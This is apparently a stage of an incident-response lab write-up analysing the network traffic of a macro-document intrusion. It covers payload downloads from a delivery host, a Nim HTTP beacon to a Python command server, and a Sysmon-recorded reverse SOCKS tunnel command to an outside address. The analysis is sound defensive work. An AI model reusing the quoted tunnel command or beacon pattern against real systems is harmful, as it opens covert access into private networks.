# Stage 3 - Malicious network traffic

Two external hosts carry this intrusion, both on port 80 and both in cleartext:

| Role | Domain | Address | Port |
| --- | --- | --- | --- |
| Payload delivery | `phishteam.xyz` | `167.71.199.191` | 80 |
| Command and control | `resolvecyber.xyz` | `167.71.222.162` | 80 |

Every request in this capture is unencrypted HTTP, which is why the request lines, user agents and command output are all readable from the pcap.

## Payload delivery

Brim, query `http phishteam.xyz | sort ts`, shows one client (`192.168.254.107`) walking through a fixed sequence against `167.71.199.191:80`:

| Request | User agent | What it is |
| --- | --- | --- |
| `GET /02dcf07/free_magicul.es` | `AppleWebKit/537.36` | first contact from the document |
| `OPTIONS /02dcf07/`, `HEAD /02dcf07/index.html` | `Microsoft Office Word 2014` | Office probing the server |
| `GET /02dcf07/index.html` | `Mozilla/4.0 (compatible; ms-office; MSOffice 16)` | the document following the probe |
| repeated `HEAD` requests | `Microsoft Office Existence Discovery` | Office checking paths exist before use |
| `GET /02dcf07/update.zip` | `WindowsPowerShell/5.1...` | the archive dropped into Startup |
| `GET /02dcf07/first.exe` | `Microsoft-CryptoAPI/10.0` | first-stage binary |
| `GET /02dcf07/first.exe` | `CertUtil URL Agent` | the same file fetched again by `certutil` |
| `GET /02dcf07/ch.exe` | `WindowsPowerShell` | tunnelling client |
| `GET /02dcf07/spf.exe` | `WindowsPowerShell` | privilege escalation tool |
| `GET /02dcf07/final.exe` | `WindowsPowerShell` | payload staged by `spf.exe` |

The source ports step through 51809, 51830, 51831, 51835, 51870, 51872, 51957, 51996 and 52006, so each fetch is a new connection rather than a reused one.

Two details are worth keeping. The URI in the first request is `free_magicul.es`, which is not the name of the document on disk (`free_magicales.docx`); the server path and the local filename differ. And `first.exe` is fetched twice by two different user agents, once through the CryptoAPI stack and once through `certutil`, which is the same download seen from both the macro and the command line.

Evidence: [malicious.URL.2.png.png](../../Evidence/04-Network-Traffic/malicious.URL.2.png.png)

## The document's own traffic

Following the HTTP stream on `packets-2022-06-20T17_13_31.477049Z.pcap` shows the obfuscated PowerShell from the macro being sent out in a request body, then the request that ends the stream:

```
HEAD /02dcf07/index.html HTTP/1.1
Authorization: Bearer <redacted>
X-Ms-CookieUr1-Requested: t
X-FeatureVersion: 1
X-IDCRL_ACCEPTED: t
User-Agent: Microsoft Office Existence Discovery
Host: phishteam.xyz
```

Frame 11, 280 bytes. The `Authorization: Bearer` value is not reproduced here. Its presence means the document was handing a token to a host that is not a Microsoft service, which is the point where the traffic stops looking like Office and starts looking like an implant channel.

Evidence: [malicious.URL.Wireshark.3.png.png](../../Evidence/04-Network-Traffic/malicious.URL.Wireshark.3.png.png)

## Command and control

The implant does not speak HTTP the way a browser does. Following the stream on `packets-2022-06-20T17_15_25.344285Z.pcap` (frame 4, 200 bytes) gives the request and the reply:

```
GET /9ab62b5?q=<base64> HTTP/1.1
Host: resolvecyber.xyz
Connection: Keep-Alive
user-agent: Nim httpclient/1.6.6

HTTP/1.0 200 OK
Server: BaseHTTP/0.3 Python/2.7.18
Date: Mon, 20 Jun 2022 17:15:25 GMT
Content-type: text/html
```

Three facts follow from those headers. The client identifies itself as `Nim httpclient/1.6.6`, so the implant was written in Nim and used the language's stock HTTP client rather than a browser stack. The server answers with `BaseHTTP/0.3 Python/2.7.18`, the header a Python `http.server` sends, so the C2 listener is a small Python script, not a commercial framework. And the `q` parameter is Base64: decoded, it carries a command and its output, as shown in [05 - Internal Reconnaissance](../05-Internal-Reconnaissance/analysis.md).

Brim, query `_path=="http" resolvecyber.xyz id.resp_p==80 | cut ts, host, uri, id.resp_p, user_agent, method | sort ts`, shows the beacon repeating every few seconds between `17:15:14.306` and `17:17:52.508` and beyond, always `GET`, always the same path, always the same user agent. That regularity is the check-in.

Evidence: [binary.paramter.4.png.png](../../Evidence/04-Network-Traffic/binary.paramter.4.png.png), [malicious.user.agent.5.png.png](../../Evidence/04-Network-Traffic/malicious.user.agent.5.png.png), [malicious.user.agent.6.png](../../Evidence/04-Network-Traffic/malicious.user.agent.6.png)

## The tunnel

Separately from the HTTP beacon, Sysmon records a second network path opened from the host at `2022-06-20 17:18:48.723`:

```
"C:\Users\benimaru\Downloads\ch.exe" client 167.71.199.191:8080 R:socks
```

`ch.exe` was downloaded from the same delivery host a few minutes earlier, and `167.71.199.191` is that host's address, not the C2 address. The `client ... R:socks` arguments are the client form of a reverse SOCKS tunnel: the host dials out and the operator gets a proxy into the internal network through it. The repository holds no copy of the binary and no hash, so the tool is identified from its arguments, not from the file.

Evidence: [reverse.socks .7.png](../../Evidence/05-Internal-Reconnaissance/reverse.socks%20.7.png)

## What this does not show

- No volume, duration or destination for exfiltration. The capture is 152.1 KB over 19 minutes and holds command traffic, not bulk transfer.
- Nothing identifies who controls `phishteam.xyz` or `resolvecyber.xyz`. Both resolve to addresses in the same range, which is consistent with one operator, but the evidence does not establish that.
- The `Authorization: Bearer` value is not reproduced, so what it grants cannot be checked from this repository.
